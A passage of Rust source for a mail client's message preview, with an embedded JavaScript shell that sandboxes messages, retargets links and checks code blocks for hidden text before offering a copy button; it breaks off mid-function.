//! Mail and file preview document construction, content sanitization and navigation policy.
use std::sync::atomic::{AtomicBool, Ordering};

/// A file's page colour (files_view::doc_page draws files on white).
pub const FILE_BG: &str = "#ffffff";

/// The shell's script: show(seq, html, bg, sandbox) loads a hidden frame and reports
/// `ready:seq` once it is laid out and its images have their sizes (or 350 ms after it was laid
/// out, whichever comes first, so nothing reflows once it shows); reveal(seq, fade) swaps it in
/// (with `fade`, a 120 ms fade over the old one, which goes once the new one is opaque) and drops
/// the old one; cancel(seq) drops a pending frame; dim(on) fades the frame on screen while the
/// next loads.
/// conv(on): the page is in a conversation (v29-thread): as tall as itself, it shows no vertical
/// scrollbar, passes the wheel on (`wheel:dy`) and is scrolled by at(y) to the part on screen.
///
/// A page under the dark conversion (dark_mail.rs) is ready once that pass ran.
///
/// Links: every link and form of a message is retargeted to a new window before it is shown.
/// A click must not load anything into the message frame: on Windows wry hooks only WebView2's
/// top-level `NavigationStarting` (frame loads go to `FrameNavigationStarting`, which wry does
/// not hook), so a plain link or `target=_self` would replace the message with the remote page;
/// on WebKitGTK and WKWebView wry's navigation handler does see frame navigations (it would hand
/// a web URL to the browser and cancel the load), but `target=_top/_parent` reaches the view's
/// own top-level navigation on every platform. New windows open in the browser or the composer.
const SHELL_JS: &str = r#"(function(){
var cur=null,nxt=null,kept=null,seq=0,arrows=false,going=[],conv=false,atY=0;
function post(m){try{window.ipc.postMessage(m)}catch(e){}}
// the view owns the OS keyboard focus once it was clicked: pass the app's shortcuts back to the native side
function kd(e){try{if(e.defaultPrevented||e.isComposing)return;var t=e.target,n=t&&t.tagName;
if(t&&(t.isContentEditable||n==='INPUT'||n==='TEXTAREA'||n==='SELECT'))return;
var k=e.key,c=e.ctrlKey||e.metaKey,a=e.altKey,fw=false;
if(e.repeat&&(k==='Delete'||k==='Enter'||k===' ')){e.preventDefault();return}
if(c&&!a){fw=['k','e','f','m'].indexOf(k.toLowerCase())>=0}
else if(!a){fw=k.length===1&&k!==' '||k==='Escape'||k==='Delete'||k==='F5'||k==='F9'||arrows&&(k==='ArrowLeft'||k==='ArrowRight')}
// in a conversation the page does not scroll itself: its scroll keys go to the reader, unless a
// scrolling area inside the message can still move that way
if(!fw&&conv&&!c&&!a&&SK.indexOf(k)>=0&&!inner(t,(k==='ArrowUp'||k==='PageUp'||k==='Home'||k===' '&&e.shiftKey)?-1:1))fw=true;
if(!fw)return;e.preventDefault();post('key:'+(c?'c':'')+(e.shiftKey?'s':'')+(a?'a':'')+(e.repeat?'r':'')+'|'+(k.length===1&&c?k.toLowerCase():k))}catch(x){}}
document.addEventListener('keydown',kd,true);
// in a conversation the reader scrolls: a vertical wheel over the page goes to it
var SK=['ArrowUp','ArrowDown','PageUp','PageDown','Home','End',' '];
// an element of the message that scrolls (overflow auto or scroll) and can still move by `dy`:
// the wheel or key is its own then (read through saved getters: a message can name its fields)
function inner(t,dy){try{for(var el=t;el&&gNT.call(el)===1;el=gPE.call(el)){var tn=gTN.call(el);if(tn==='HTML'||tn==='BODY')return false;
var oy=gCS(el).overflowY;if((oy==='auto'||oy==='scroll')&&gSH.call(el)>gCH.call(el)+1){var st=gST.call(el);if(dy<0?st>0:st+gCH.call(el)<gSH.call(el)-1)return true}}}catch(x){}return false}
function wh(e){try{if(!conv||Math.abs(e.deltaY)<=Math.abs(e.deltaX)||inner(e.target,e.deltaY))return;e.preventDefault();
var k=e.deltaMode===1?40:e.deltaMode===2?400:1;post('wheel:'+Math.round(e.deltaY*k))}catch(x){}}
document.addEventListener('wheel',wh,{passive:false,capture:true});
// A message can name its own elements (<img name="URL">, <form><input name="setAttribute">):
// named access beats the built-in members of `document` and of forms, so nothing here reads a
// member of a message's document or element directly. Everything goes through the prototypes
// (saved before any message exists), and the "handlers attached" mark lives in a WeakSet.
// (mailview::sanitize_mail_html also drops the names that could shadow, as a second layer.)
var DP=Document.prototype,EP=Element.prototype,ET=EventTarget.prototype;
function dget(n){return Object.getOwnPropertyDescriptor(DP,n).get}
var gURL=dget('URL'),gBody=dget('body'),gDE=dget('documentElement'),gView=dget('defaultView'),gReady=dget('readyState'),
qsa=DP.querySelectorAll,addL=ET.addEventListener,setAttr=EP.setAttribute,
gCls=Object.getOwnPropertyDescriptor(EP,'classList').get,cHas=DOMTokenList.prototype.contains,seen=new WeakSet(),
gImgDone=Object.getOwnPropertyDescriptor(HTMLImageElement.prototype,'complete').get;
// the message's images have what they need to lay out (loaded, failed or blocked): the page will
// not reflow under the reader once it shows (a few hundred at most are looked at)
function imgsDone(d){try{var im=qsa.call(d,'img');for(var i=0;i<im.length&&i<300;i++){if(!gImgDone.call(im[i]))return false}return true}catch(e){return true}}
function fix(d,f){try{var a=qsa.call(d,'a,area,form');for(var i=0;i<a.length;i++){try{setAttr.call(a[i],'target','_blank')}catch(e){}}}catch(e){}
try{if(!seen.has(d)){seen.add(d);var t=0,p=function(){if(t)return;t=1;requestAnimationFrame(function(){t=0;post('dirty')})};
addL.call(d,'keydown',kd,true);addL.call(d,'wheel',wh,{passive:false,capture:true});addL.call(d,'scroll',p,true);addL.call(d,'load',p,true);addL.call(d,'selectionchange',p);addL.call(gView.call(d),'resize',p);
// the body's own right-click menu (ui/body_menu.rs JS)
 var at=window.__bb&&window.__bb.menuAttach;if(at)at(d);
 readerTools(d,f)}}catch(e){}}
 function readerTools(d,f){
 // Mail cannot run its own script. Only these app-created buttons can post clipboard text.
 var style=mkEl.call(d,'style');
 style.textContent='::highlight(mdmail-search){background:#f3cb82;color:#20160d}';
 ownSheets.add(style);
 addC.call(gDE.call(d),style);
 var terms=f._terms;
 if(terms.length)try{
 var esc=function(s){return s.replace(/[.*+?^${}()|[\]\\]/g,'\\$&')};
 var re=new RegExp(terms.slice().sort(function(a,b){return b.length-a.length}).map(esc).join('|'),'giu');
 var w=gView.call(d),walker=DP.createTreeWalker.call(d,gBody.call(d),NodeFilter.SHOW_TEXT),r=new w.Highlight(),n,count=0;
 while(r.size<1000&&count++<5000&&(n=walker.nextNode())){
 var parent=gPE.call(n),tag=gTN.call(parent);
 if(tag==='STYLE'||tag==='SCRIPT'||tag==='TEXTAREA'||tag==='TITLE')continue;
 re.lastIndex=0;
 var piece=n.nodeValue,m;
 while(r.size<1000&&(m=re.exec(piece))){var range=DP.createRange.call(d);range.setStart(n,m.index);range.setEnd(n,re.lastIndex);r.add(range)}
 }
 w.CSS.highlights.set('mdmail-search',r);
 }catch(e){}
 // the Copy code buttons are the shell's own (codeBuild): nothing is put into the message
 addL.call(d,'scroll',function(){if(cbox)requestAnimationFrame(codePlace)},true);
 }
function laidOut(d){try{return gURL.call(d)==='about:srcdoc'&&gReady.call(d)!=='loading'&&!!gBody.call(d)&&!cHas.call(gCls.call(gDE.call(d)),'mdmail-dark-pending')}catch(e){return false}}
// the page's height, for the reader to size the body's slot to (webview.rs page_height): the
// bottom of a 1px sentinel put after everything in the body (cleared past floats; the last block's bottom
// margin stays above it instead of collapsing through the body), plus the body's own bottom edge
// and anything positioned that reaches lower. Everything is read through the saved prototypes and
// the shell's own getComputedStyle. Posted once before `revealed`, then whenever the body changes
// size or its view does (and once more half a second after the last change); a height that comes back within 400 ms (a scrollbar that comes and
// goes, or a cycle of them) settles on the largest of them.
var gCS=window.getComputedStyle,mkEl=DP.createElement,addC=Node.prototype.appendChild,gBCR=EP.getBoundingClientRect,
gST=Object.getOwnPropertyDescriptor(EP,'scrollTop').get,sST=Object.getOwnPropertyDescriptor(EP,'scrollTop').set,
gSW=Object.getOwnPropertyDescriptor(EP,'scrollWidth').get,gCW=Object.getOwnPropertyDescriptor(EP,'clientWidth').get,
gCH=Object.getOwnPropertyDescriptor(EP,'clientHeight').get,gSH=Object.getOwnPropertyDescriptor(EP,'scrollHeight').get,
gPE=Object.getOwnPropertyDescriptor(Node.prototype,'parentElement').get,gNT=Object.getOwnPropertyDescriptor(Node.prototype,'nodeType').get,
gTN=Object.getOwnPropertyDescriptor(EP,'tagName').get;
function height(f,asked,content){try{var d=f.contentDocument,b=gBody.call(d),top=gST.call(gDE.call(d))||0;
if(!f._sent){var x=mkEl.call(d,'div');x.style.cssText='clear:both;display:block;height:1px;margin:0;padding:0;border:0;visibility:hidden';addC.call(b,x);f._sent=x}
var cs=gCS(b),h=gBCR.call(f._sent).bottom+top+(parseFloat(cs.paddingBottom)||0)+(parseFloat(cs.borderBottomWidth)||0)+(parseFloat(cs.marginBottom)||0);
var pos=qsa.call(d,'body *');for(var i=0;i<pos.length&&i<4000;i++){var p=gCS(pos[i]).position;if(p==='absolute'||p==='fixed'){var r=gBCR.call(pos[i]);if(r.height>0)h=Math.max(h,r.bottom+top)}}
// a page wider than its view also carries the horizontal scrollbar under it
var de=gDE.call(d);if(gSW.call(de)>gCW.call(de)+1)h+=Math.max(0,gCH.call(f)-gCH.call(de));
// and whatever still overflows the view it has now is room it needs, over the height asked for
// (the slot is placed on whole device pixels and can come out a pixel short of it)
var over=content?0:gSH.call(de)-gCH.call(de);if(over>0)h=Math.max(h,Math.max(asked,gCH.call(f))+over);
return Math.ceil(h)}catch(e){return 0}}
// wider than the view (a fixed-width newsletter): the reader gives it its full width
function wide(f){try{var e=gDE.call(f.contentDocument);return gSW.call(e)>gCW.call(e)+1?1:0}catch(e){return 0}}
function watch(f,s){var last=-1,hist=[],timer=0,bad={};
// half a second after the last change the page is measured once more by its content alone: a
// smaller height the clamp kept out is taken then, unless that same height already overflowed
function settle(){timer=0;if(seq!==s||cur!==f)return;var h=height(f,0,true);if(h>0&&h<last&&!bad[h]){var was=last;last=h;
hist=[{h:h,t:Date.now(),from:was}];post('resize:'+s+':'+h+':'+wide(f))}}
function m(first){if(seq!==s||cur!==f)return;var h=height(f,last,conv),now=Date.now(),rep=false,top=h;for(var i=0;i<hist.length;i++){if(now-hist[i].t<400){if(hist[i].h===h&&hist[i].h!==last)rep=true;top=Math.max(top,hist[i].h)}}if(rep)h=top;if(timer)clearTimeout(timer);timer=setTimeout(settle,500);if(h===last)return;
// a settled height that grew again overflowed: not tried again
if(hist.length===1&&hist[0].from&&h>last)bad[last]=1;
hist.push({h:h,t:now});if(hist.length>4)hist.shift();last=h;post((first?'height:':'resize:')+s+':'+h+':'+wide(f))}
m(true);try{new ResizeObserver(function(){m(false);if(cbox&&cur===f)requestAnimationFrame(codePlace)}).observe(gBody.call(f.contentDocument))}catch(e){}
// the view itself resized (the slot took the new height or width): what overflows it now counts
// (in a conversation the view is cut to what shows, every scroll: that is no new height)
try{addL.call(gView.call(f.contentDocument),'resize',function(){if(!conv)requestAnimationFrame(function(){m(false)})})}catch(e){}}
// "Copy code" over each <pre><code> of the page on screen (at most 80). The buttons are drawn in
// the shell's own document, above the frame, so no style of the message reaches them: a message
// cannot hide one, stretch it over the page or move it off its block. Only a block that shows
// gets one, and a click copies only the text that shows in it (`seenText`: no display:none,
// transparent, tiny or moved-away runs). At the click the button is checked again: as drawn, a
// small box inside its block, or nothing is copied.
var cbox=null,gFC=Object.getOwnPropertyDescriptor(Node.prototype,'firstChild').get,gNS=Object.getOwnPropertyDescriptor(Node.prototype,'nextSibling').get,
gNV=Object.getOwnPropertyDescriptor(Node.prototype,'nodeValue').get,gConn=Object.getOwnPropertyDescriptor(Node.prototype,'isConnected').get,
gSL=Object.getOwnPropertyDescriptor(EP,'scrollLeft').get,qs1=EP.querySelector,CODE_MAX=131072;
function alpha(c){var m=/rgba?\(([^)]*)\)/.exec(c||'');if(!m)return c==='transparent'?0:1;var p=m[1].split(/[,\/]/);return p.length>3?parseFloat(p[3]):1}
// a colour as [r,g,b] (a computed rgb()/rgba(), or #rrggbb); null when it is not one
function rgb3(c){var m=/rgba?\(([^)]*)\)/.exec(c||'');if(m){var p=m[1].split(/[\s,\/]+/).filter(function(x){return x!==''});return p.length>=3?[+p[0],+p[1],+p[2]]:null}
m=/^#([0-9a-f]{2})([0-9a-f]{2})([0-9a-f]{2})/i.exec(c||'');return m?[parseInt(m[1],16),parseInt(m[2],16),parseInt(m[3],16)]:null}
function lum(c){var v=c.map(function(x){x/=255;return x<=0.03928?x/12.92:Math.pow((x+0.055)/1.055,2.4)});return 0.2126*v[0]+0.7152*v[1]+0.0722*v[2]}
// what an element's text is painted on: every background up the tree composited (a translucent one
// blends with what is under it) down to the first opaque one, or the frame's own; null over a picture
// or a gradient (what shows can't be told: taken as not shown)
function under(el){var layers=[],base=null;for(var e=el;e&&gNT.call(e)===1;e=gPE.call(e)){var cs=gCS(e);if(cs.backgroundImage&&cs.backgroundImage!=='none')return null;
var a=alpha(cs.backgroundColor),c=rgb3(cs.backgroundColor);if(a<=0||!c)continue;if(a>=0.999){base=c;break}layers.push([c,a])}
// the frame's own background under all of it when no box on the way is opaque
if(!base)base=rgb3((cur&&cur._bg)||'#ffffff')||[255,255,255];
// each translucent background over what is under it, the farthest first (alpha compositing)
for(var i=layers.length-1;i>=0;i--){var l=layers[i];base=[0,1,2].map(function(k){return l[0][k]*l[1]+base[k]*(1-l[1])})}return base}
// text in about the colour of what it is on (under 1.5:1), or on a picture or a gradient, does not show
function faint(cs,el){var fg=rgb3(cs.webkitTextFillColor||cs.color),bg=under(el);if(!fg)return false;if(!bg)return true;var a=lum(fg),b=lum(bg);return (Math.max(a,b)+0.05)/(Math.min(a,b)+0.05)<1.5}
// a transform that shrinks, mirrors or turns what it draws (a plain move is no harm)
function squashed(cs){var t=cs.transform;if(t&&t!=='none'){var m=/^matrix\(([^)]*)\)/.exec(t);if(!m)return true;var v=m[1].split(',').map(parseFloat);
if(Math.hypot(v[0],v[1])<0.5||Math.hypot(v[2],v[3])<0.5||v[0]<=0||v[3]<=0)return true}
if(cs.scale&&cs.scale!=='none'&&cs.scale.split(/\s+/).some(function(x){return parseFloat(x)<0.5}))return true;if(cs.rotate&&cs.rotate!=='none'&&parseFloat(cs.rotate)!==0)return true;
return !!cs.zoom&&parseFloat(cs.zoom)<0.5}
// drawn through a filter or a mask (either can make it see-through or blank)
function veiled(cs){var mk=cs.maskImage||cs.webkitMaskImage;return !!(cs.filter&&cs.filter!=='none'||mk&&mk!=='none'||cs.mixBlendMode&&cs.mixBlendMode!=='normal')}
// an element the reader cannot see: not laid out, hidden, faint, coloured like what it is on, tiny,
// filtered, masked, squashed, clipped away or moved off its block
function unseen(el,box){var cs=gCS(el);if(cs.display==='none'||cs.visibility!=='visible'||parseFloat(cs.opacity)<0.5||parseFloat(cs.fontSize)<6||alpha(cs.color)<0.5||alpha(cs.webkitTextFillColor||cs.color)<0.5)return true;
if(cs.clipPath&&cs.clipPath!=='none'||cs.clip&&cs.clip!=='auto')return true;
if(veiled(cs)||squashed(cs))return true;
var r=gBCR.call(el);if(cs.overflow!=='visible'&&(r.width<1||r.height<1))return true;
if(faint(cs,el))return true;
return !!box&&r.width>0&&r.height>0&&(r.right<=box[0]||r.left>=box[2]||r.bottom<=box[1]||r.top>=box[3])}
// the block itself shows: every element up to the page's root is visible, not faded out (the
// product of their opacities), not filtered, masked or squashed
function blockShows(pre){try{if(!gConn.call(pre))return false;var op=1;for(var e=pre;e&&gNT.call(e)===1;e=gPE.call(e)){var cs=gCS(e);if(cs.display==='none'||cs.visibility!=='visible')return false;op*=parseFloat(cs.opacity);if(op<0.5)return false;
if(veiled(cs)||squashed(cs))return false}
var cs2=gCS(pre);return alpha(cs2.color)>=0.5&&parseFloat(cs2.fontSize)>=6&&!faint(cs2,pre)}catch(e){return false}}
var mkR=DP.createRange,rSel=Range.prototype.selectNodeContents,rRects=Range.prototype.getClientRects,rStart=Range.prototype.setStart,rEnd=Range.prototype.setEnd,
efps=DP.elementsFromPoint,nCont=Node.prototype.contains,mtch=EP.matches,gSheets=dget('styleSheets'),gFonts=dget('fonts'),ffEach=FontFaceSet.prototype.forEach,
gOD=Object.getOwnPropertyDescriptor(Node.prototype,'ownerDocument').get,sTC=Object.getOwnPropertyDescriptor(Node.prototype,'textContent').set,qsaE=EP.querySelectorAll,
codeOff=0,codeWhy='',codeTrick='',codeCut=0,placeCut=0,sheeted=new WeakSet(),ownSheets=new WeakSet(),CODE_ELS=4000,CODE_PTS=20000,PAGE_ELS=20000;
// the shell's own rule in the page: code reads left to right, in a right-to-left mail too (a
// message that still turns something in a block right to left is refused, `tricky`)
function codeSheet(d){try{if(sheeted.has(d))return;sheeted.add(d);var s=mkEl.call(d,'style');ownSheets.add(s);sTC.call(s,'pre,pre code{direction:ltr!important;unicode-bidi:isolate!important}');addC.call(gDE.call(d),s)}catch(e){}}
// what of `pre`'s content the reader can reach: its whole scrolled area, cut by itself and by every
// box around it that clips without scrolling, up to the page itself (a body or html that hides its
// overflow clips at the frame's own view: a long line past it can never be seen)
function reach(pre){var p=gBCR.call(pre),L=p.left-gSL.call(pre),T=p.top-gST.call(pre),b=[L,T,L+Math.max(gSW.call(pre),p.width),T+Math.max(gSH.call(pre),p.height)],w=gView.call(gOD.call(pre));
for(var e=pre;e&&gNT.call(e)===1;e=gPE.call(e)){var tn=gTN.call(e),cs=gCS(e);
if(tn==='BODY'||tn==='HTML'){if(/hidden|clip/.test(cs.overflowX)){b[0]=Math.max(b[0],0);b[2]=Math.min(b[2],w.innerWidth)}if(/hidden|clip/.test(cs.overflowY)){b[1]=Math.max(b[1],0);b[3]=Math.min(b[3],w.innerHeight)}continue}
var r=gBCR.call(e);
if(/hidden|clip/.test(cs.overflowX)){b[0]=Math.max(b[0],r.left);b[2]=Math.min(b[2],r.right)}if(/hidden|clip/.test(cs.overflowY)){b[1]=Math.max(b[1],r.top);b[3]=Math.min(b[3],r.bottom)}}return b}
// the page's style rules as the browser read them (CSSOM: escapes undone), through @import,
// @media, @supports, @layer, @container and nesting: each rule's selector and whether it only
// sets what cannot change the text (outline, cursor, transitions, underline), and the families
// of its @font-face rules. null when a sheet can't be read (then nothing is copied).
// what a rule depending on the reader's own actions (pointer, focus, a link's target, a field's
// state) may change: colours, the cursor, an underline, no outline. Anything else could show or
// hide something only while the reader looks (and not at the click, the pointer then on our button)
var DYN=/:(hover|active|focus|focus-within|focus-visible|target|target-within|visited|checked|indeterminate|open|closed|popover-open|modal|fullscreen|picture-in-picture|playing|paused|seeking|buffering|stalled|muted|volume-locked|autofill|-webkit-autofill|user-invalid|user-valid|invalid|valid|placeholder-shown|current|past|future|state)(?![\w-])/i;
function dynSafe(st){if(!st)return true;for(var i=0;i<st.length;i++){var p=st[i],v=st.getPropertyValue(p);
if(/^(color|cursor|text-decoration-color|text-decoration-style|text-decoration-skip-ink|caret-color|-webkit-tap-highlight-color)$/.test(p))continue;
if(p==='text-decoration-line'&&/^(none|underline)$/.test(v))continue;if(p==='text-decoration-thickness'&&/^(auto|from-font|initial)$/.test(v))continue;
if(p==='outline-style'&&/^(none|initial)$/.test(v)||p==='outline-width'&&(px(v)===0||/^(initial|medium)$/.test(v)&&st.getPropertyValue('outline-style')==='none')||p==='outline-color'||p==='outline-offset'&&st.getPropertyValue('outline-style')==='none')continue;
return false}return true}
function walkRules(rs,out,depth){if(depth>8)return false;for(var i=0;i<rs.length;i++){var r=rs[i];
if(typeof r.selectorText==='string')out.sel.push([r.selectorText,r.style]);
if(r.type===3){if(r.styleSheet&&!walkSheet(r.styleSheet,out,depth+1))return false;continue}
if(r.type===5){var f=r.style&&r.style.getPropertyValue('font-family');if(f)out.fonts.push(f)}
if(r.cssRules&&r.cssRules.length&&!walkRules(r.cssRules,out,depth+1))return false}return true}
function walkSheet(sh,out,depth){var rs;try{rs=sh.cssRules}catch(e){return false}return !!rs&&walkRules(rs,out,depth)}
// (the app's own sheets in the page, the search highlight and the code direction, are not the message's)
function pageRules(d){var out={sel:[],fonts:[]};try{var ss=gSheets.call(d);for(var i=0;i<ss.length;i++){if(ownSheets.has(ss[i].ownerNode))continue;if(!walkSheet(ss[i],out,0))return null}}catch(e){return null}return out}
function famList(s){return String(s||'').split(',').map(function(x){return x.trim().replace(/^["']|["']$/g,'').toLowerCase()}).filter(function(x){return x!==''})}
// The block's style is checked against a reference, not a list of tricks (v32-copycode). A
// reference <pre><code> holding one of each tag allowed in code is built once per page in a closed
// shadow root (no style of the message reaches it: `:host{all:initial!important}` from inside wins
// over any outer rule, important or layered), its computed style read and the host removed. Then
// EVERY computed property of the pre, of each box between it and the code, of the code and of
// everything in it is compared with the reference element of its tag; a difference is let through
// only for a short list (`refOk`): colours (text, background with no picture and an ordinary
// clip), weight and style, a thin underline in the text's colour, the sizes layout gives every box,
// and for the pre and the code a plain box around the text (padding, margin, border, radius,
// scrolling). Any other difference refuses. The pre's ancestors are refused for anything that can
// paint over, fade, clip, reorder or stack the pre (`upOk`). Elements whose box (with outline and
// shadows) reaches over the pre must paint nothing at all (`overOk`). Before all of that: a sheet
// that can't be read, ::first-line / ::first-letter / ::selection / ::target-text /
// ::spelling-error / ::grammar-error / ::highlight() rules, text in the pre outside the code,
// tags other than the allowed ones, contenteditable, a font the page brings, a family outside the
// monospace list, any :hover / :active / :focus rule matching the block, and limits.
var REFTAGS=['SPAN','A','B','I','EM','STRONG','U','FONT','MARK'],INTAGS=/^(SPAN|A|B|I|EM|STRONG|U|FONT|MARK|BR|WBR)$/,refCache=new WeakMap(),
attachSh=EP.attachShadow,gIsCE=Object.getOwnPropertyDescriptor(HTMLElement.prototype,'isContentEditable').get,
MONO=['monospace','ui-monospace','consolas','menlo','monaco','courier new','courier','sf mono','sfmono-regular','liberation mono','dejavu sans mono','lucida console',
'lucida sans typewriter','roboto mono','source code pro','fira code','fira mono','cascadia code','cascadia mono','jetbrains mono','ubuntu mono','andale mono','noto sans mono',
'noto mono','droid sans mono','hack','inconsolata','ibm plex mono','pt mono','segoe ui mono','courier 10 pitch','nimbus mono l','nimbus mono ps','freemono','bitstream vera sans mono','sf mono regular',
'gitlab mono','sfmono-medium','sf mono medium','cousine','anonymous pro','overpass mono','space mono','victor mono','iosevka','operator mono','go mono','courier prime','red hat mono',
'geist mono','monaspace neon','commit mono','input mono','lucida typewriter','meslo lg s','meslo lg m','fantasque sans mono','mononoki','sometype mono','azeret mono','martian mono'];
function px(v){var n=parseFloat(v);return isNaN(n)?0:n}
function contrast(a,b){var x=lum(a),y=lum(b);return (Math.max(x,y)+0.05)/(Math.min(x,y)+0.05)}
function ownText(e){for(var n=gFC.call(e);n;n=gNS.call(n))if(gNT.call(n)===3&&/\S/.test(gNV.call(n)))return true;return false}
// how far a box's paint reaches past its border box: its outline, box shadows and text shadows
function overhang(cs){var o=0;if(cs.outlineStyle&&cs.outlineStyle!=='none')o=Math.max(o,px(cs.outlineWidth)+Math.abs(px(cs.outlineOffset)));
[cs.boxShadow,cs.textShadow,/drop-shadow/.test(cs.filter||'')?cs.filter:''].forEach(function(s){if(s&&s!=='none'){var nums=(s.replace(/rgba?\([^)]*\)/g,'').match(/-?[\d.]+px/g)||[]);var t=0;for(var i=0;i<nums.length;i++)t+=Math.abs(parseFloat(nums[i]));o=Math.max(o,t)}});
if(cs.borderImageSource&&cs.borderImageSource!=='none'){var bo=(cs.borderImageOutset||'').split(/\s+/),bw=Math.max(px(cs.borderTopWidth),px(cs.borderRightWidth),px(cs.borderBottomWidth),px(cs.borderLeftWidth));
bo.forEach(function(x){o=Math.max(o,/px$/.test(x)?px(x):parseFloat(x)*bw||0)})}return o}
// a pseudo-box with content that is placed out of its flow position: positioned, transformed or
// pulled by a negative margin (it can be drawn anywhere)
function movedPseudo(ps){return ps.content&&ps.content!=='none'&&ps.content!=='normal'&&(ps.position!=='static'||ps.transform&&ps.transform!=='none'||ps.translate&&ps.translate!=='none'||
[ps.marginTop,ps.marginRight,ps.marginBottom,ps.marginLeft].some(function(v){return px(v)<0})||ps.filter&&ps.filter!=='none')}
function snap(cs){var o={};for(var i=0;i<cs.length;i++){var p=cs[i];o[p]=cs.getPropertyValue(p)}return o}
// the reference styles of this page: {PRE, CODE, SPAN, A, ...} (property -> value)
function refStyles(d){var got=refCache.get(d);if(got)return got;
var host=mkEl.call(d,'div');setAttr.call(host,'style','all:initial!important;direction:ltr!important;unicode-bidi:isolate!important;position:absolute!important;left:-100000px!important;top:0!important;width:800px!important;display:block!important');
var root=attachSh.call(host,{mode:'closed'}),st=mkEl.call(d,'style');sTC.call(st,':host{all:initial!important;direction:ltr!important;unicode-bidi:isolate!important;display:block!important}');addC.call(root,st);
var pre=mkEl.call(d,'pre'),code=mkEl.call(d,'code'),els={PRE:pre,CODE:code};addC.call(root,pre);addC.call(pre,code);
for(var i=0;i<REFTAGS.length;i++){var t=REFTAGS[i],e=mkEl.call(d,t.toLowerCase());if(t==='A')setAttr.call(e,'href','#x');sTC.call(e,'x');addC.call(code,e);els[t]=e}
addC.call(gDE.call(d),host);var out={};for(var k in els)out[k]=snap(gCS(els[k]));host.remove();refCache.set(d,out);return out}
// a page font or a family outside the monospace list
function famOk(v,fams){var l=famList(v);return l.length>0&&l.every(function(x){return MONO.indexOf(x)>=0&&!fams[x]})}
var USED=/^(width|height|inline-size|block-size|min-inline-size|min-block-size|transform-origin|perspective-origin|-webkit-locale|x|y|r|rx|ry|cx|cy|d)$/;
var HARMLESS=/^(caret-color|accent-color|color-scheme|forced-color-adjust|print-color-adjust|-webkit-print-color-adjust|text-rendering|-webkit-font-smoothing|font-synthesis.*|image-rendering|shape-rendering|quotes|orphans|widows|speak|user-select|-webkit-user-select|pointer-events|-webkit-tap-highlight-color|list-style.*|border-collapse|border-spacing|-webkit-border-horizontal-spacing|-webkit-border-vertical-spacing|caption-side|empty-cells|text-size-adjust|-webkit-text-size-adjust|text-align|text-align-last|text-justify|word-break|overflow-wrap|word-wrap|line-break|text-wrap.*|white-space|fill.*|stroke.*|marker.*|stop-.*|flood-.*|lighting-color|clip-rule|color-interpolation.*|dominant-baseline|alignment-baseline|baseline-shift|text-anchor|vector-effect|buffered-rendering|mask-type|paint-order|resize|-webkit-rtl-ordering|ruby-position|font-kerning|font-optical-sizing)$/;
var BOX=/^(margin-(top|right|bottom|left)|padding-(top|right|bottom|left)|border-(top|right|bottom|left)-(width|style|color)|border-(top-left|top-right|bottom-left|bottom-right|start-start|start-end|end-start|end-end)-radius|overflow-x|overflow-y|overflow|overflow-block|overflow-inline|max-width|max-height|min-width|min-height|max-inline-size|max-block-size|box-sizing|scrollbar-gutter|overscroll-behavior.*|scroll-behavior|overflow-anchor|margin-(block|inline)-(start|end)|padding-(block|inline)-(start|end)|border-(block|inline)-(start|end)-(width|style|color))$/;
// whether property `p` of element `e` (computed `v`, the reference's `rv`) may differ; `role`:
// 'pre', 'chain' (the code and any box between it and the pre) or 'in'
function refOk(p,v,rv,cs,role,ctx){
if(USED.test(p)||HARMLESS.test(p))return true;
switch(p){
case 'color':return true;
case 'background-color':return true;
case 'background-clip':case '-webkit-background-clip':return /^(border-box|padding-box)(,\s*(border-box|padding-box))*$/.test(v);
case 'font-weight':case 'font-style':return true;
case 'font-family':return famOk(v,ctx.fams);
case 'font-size':return px(v)>=9&&px(v)<=48;
case 'line-height':return v==='normal'||px(v)>=1.0*px(cs.fontSize)&&px(v)<=3*px(cs.fontSize);
case 'unicode-bidi':return /^(normal|isolate)$/.test(v);
case 'white-space-collapse':return /^(preserve|break-spaces)$/.test(v);
case 'tab-size':return px(v)<=8;
case 'hyphens':return v==='manual'||v==='none';
case 'cursor':return /^(auto|default|text|pointer)$/.test(v);
// a scrollbar that shows (hidden or recoloured ones hide that there is more)
case 'scrollbar-width':return v==='auto'||v==='thin';
case 'scrollbar-color':return v==='auto';
case '-webkit-text-fill-color':return v===cs.color;
case 'text-decoration-line':return v==='underline';
case 'text-decoration':return /underline/.test(v)&&!/line-through|overline|blink/.test(v);
case 'text-decoration-color':return cs.textDecorationLine==='none'||v===cs.color;
case 'text-decoration-style':return v==='solid';
case 'text-decoration-thickness':return /^(auto|from-font)$/.test(v)||px(v)<=0.15*px(cs.fontSize);
case 'text-underline-offset':return v==='auto'||Math.abs(px(v))<=0.3*px(cs.fontSize);
case 'text-underline-position':case 'text-decoration-skip-ink':return true;
case 'outline-color':return cs.outlineStyle==='none';
case 'column-rule-color':return cs.columnRuleStyle==='none';
case 'text-emphasis-color':return cs.textEmphasisStyle==='none';
case '-webkit-text-stroke-color':return px(cs.webkitTextStrokeWidth)===0;
case 'display':return role==='pre'?/^(block|flow-root)$/.test(v):role==='chain'?/^(inline|block)$/.test(v):false;
case 'position':return role==='pre'&&v==='relative';
case 'top':case 'right':case 'bottom':case 'left':case 'inset-block-start':case 'inset-block-end':case 'inset-inline-start':case 'inset-inline-end':return role==='pre'&&(v==='auto'||px(v)===0);
}
// a colour that is the text's own (currentcolor: border, rule, caret, emphasis, ... colours follow
// the text's colour, which may differ): nothing more than the text's colour
if(/-color$/.test(p)&&p!=='background-color'&&v===cs.color)return true;
// a side's border colour where that side draws no border (it follows the text's colour)
var bm=/^border-(.+)-color$/.exec(p);if(bm){var bst=cs.getPropertyValue('border-'+bm[1]+'-style'),bw=cs.getPropertyValue('border-'+bm[1]+'-width');if(bst==='none'||bst==='hidden'||px(bw)===0)return true}
// a plain box around the text: the pre's and the code's own padding, margin, border and scrolling
if((role==='pre'||role==='chain')&&BOX.test(p)){
if(/^margin|^padding/.test(p))return px(v)>=0;
if(/-width$/.test(p))return px(v)<=(role==='pre'?6:2);
if(/-style$/.test(p))return /^(none|hidden|solid|dashed|dotted)$/.test(v);
if(/^overflow(-x|-y|-block|-inline)?$/.test(p))return role==='pre'?/^(visible|auto|scroll)$/.test(v):v==='visible';
return true}
return false}
// an ancestor of the pre: nothing that can paint over, fade, clip, reorder or stack it
function upOk(e){var cs=gCS(e);
if(cs.visibility!=='visible'||cs.contentVisibility&&cs.contentVisibility!=='visible')return 'visibility';
